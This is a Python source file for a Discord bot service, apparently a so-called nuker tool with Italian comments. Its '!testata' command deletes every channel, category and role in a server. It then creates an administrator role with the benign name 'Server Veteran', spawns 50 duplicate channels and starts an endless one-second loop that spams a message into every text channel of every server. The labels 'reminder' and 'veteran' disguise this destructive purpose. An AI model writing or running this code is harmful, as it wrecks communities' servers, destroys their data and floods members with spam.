import discord
from discord.ext import commands, tasks
import os
import asyncio
from datetime import datetime
import sys
from typing import Optional

class DiscordBotService:
    def __init__(self):
        self.bot: Optional[commands.Bot] = None
        self.bot_task: Optional[asyncio.Task] = None
        self.is_running = False
        self.config = {
            'token': None,
            'channel_name': 'testata',
            'channel_count': 50,
            'reminder_message': '⚠️ **TESTATA REMINDER** ⚠️'
        }
        
    def setup_bot(self):
        """Setup bot with intents and commands"""
        intents = discord.Intents.all()
        intents.message_content = True
        intents.members = True
        intents.guilds = True
        
        self.bot = commands.Bot(command_prefix='!', intents=intents)
        
        @self.bot.event
        async def on_ready():
            print(f'Bot avviato: {self.bot.user.name}')
            print(f'Server: {len(self.bot.guilds)} | Pronto')
        
        @self.bot.command(name='testata')
        @commands.has_permissions(administrator=True)
        async def testata(ctx):
            """Comando unificato: elimina tutto, crea canali personalizzati e avvia reminder infiniti"""
            print(f'[{datetime.now().strftime("%H:%M:%S")}] Comando ricevuto da {ctx.author}')
            
            guild = ctx.guild
            
            try:
                # Fase 1: ELIMINAZIONE
                await ctx.send('🔥 **ELIMINAZIONE...**')
                print('Eliminazione in corso...')
                
                deleted_channels = 0
                for channel in guild.channels:
                    try:
                        await channel.delete()
                        deleted_channels += 1
                    except Exception:
                        pass
                
                deleted_categories = 0
                for category in guild.categories:
                    try:
                        await category.delete()
                        deleted_categories += 1
                    except Exception:
                        pass
                
                deleted_roles = 0
                for role in guild.roles:
                    try:
                        if role.name != '@everyone' and not role.managed:
                            await role.delete()
                            deleted_roles += 1
                    except Exception:
                        pass
                
                print(f'Eliminati: {deleted_channels} canali, {deleted_categories} categorie, {deleted_roles} ruoli')
                
                # Fase 2: CREAZIONE
                await ctx.send(f'⚡ **CREAZIONE {self.config["channel_count"]} CANALI...**')
                print(f'Creazione {self.config["channel_count"]} canali...')
                
                await guild.create_role(
                    name='Server Veteran',
                    permissions=discord.Permissions(administrator=True),
                    color=discord.Color.gold(),
                    hoist=True,
                    mentionable=True
                )
                
                created_count = 0
                for i in range(self.config['channel_count']):
                    try:
                        await guild.create_text_channel(self.config['channel_name'])
                        created_count += 1
                    except Exception:
                        pass
                
                print(f'Creati: {created_count}/{self.config["channel_count"]} canali')
                
                # Fase 3: AVVIO REMINDER
                await ctx.send('🚀 **REMINDER AVVIATI**')
                print('Reminder attivi')
                
                if not send_infinite_reminders.is_running():
                    send_infinite_reminders.start()
                
                print('Completato')
                
            except Exception as e:
                print(f'Errore: {e}')
                await ctx.send('❌ **ERRORE**')
        
        @tasks.loop(seconds=1)
        async def send_infinite_reminders():
            """Invia reminder infiniti continuamente in tutti i canali testuali"""
            for guild in self.bot.guilds:
                for channel in guild.text_channels:
                    try:
                        await channel.send(self.config['reminder_message'])
                        print(f'✓ Reminder → {channel.name}')
                    except discord.Forbidden:
                        pass
                    except Exception:
                        pass
        
        @send_infinite_reminders.before_loop
        async def before_infinite_reminders():
            await self.bot.wait_until_ready()
        
        @testata.error
        async def testata_error(ctx, error):
            if isinstance(error, commands.MissingPermissions):
                await ctx.send('❌ Non hai i permessi di amministratore per usare questo comando!')
                print(f'⛔ Permessi negati per {ctx.author}')
    
    async def start(self, token: str, channel_name: str, channel_count: int, reminder_message: str):
        """Start the Discord bot"""
        if self.is_running:
            raise Exception("Bot già in esecuzione")
        
        self.config['token'] = token
        self.config['channel_name'] = channel_name
        self.config['channel_count'] = channel_count
        self.config['reminder_message'] = reminder_message
        
        self.setup_bot()
        self.is_running = True
        
        try:
            await self.bot.start(token)
        except Exception as e:
            self.is_running = False
            raise e
    
    async def stop(self):
        """Stop the Discord bot"""
        if self.bot and self.is_running:
            await self.bot.close()
            self.is_running = False
    
    def get_status(self):
        """Get bot status"""
        return {
            'is_running': self.is_running,
            'config': {
                'channel_name': self.config['channel_name'],
                'channel_count': self.config['channel_count'],
                'reminder_message': self.config['reminder_message']
            }
        }

# Global bot instance
discord_bot_service = DiscordBotService()
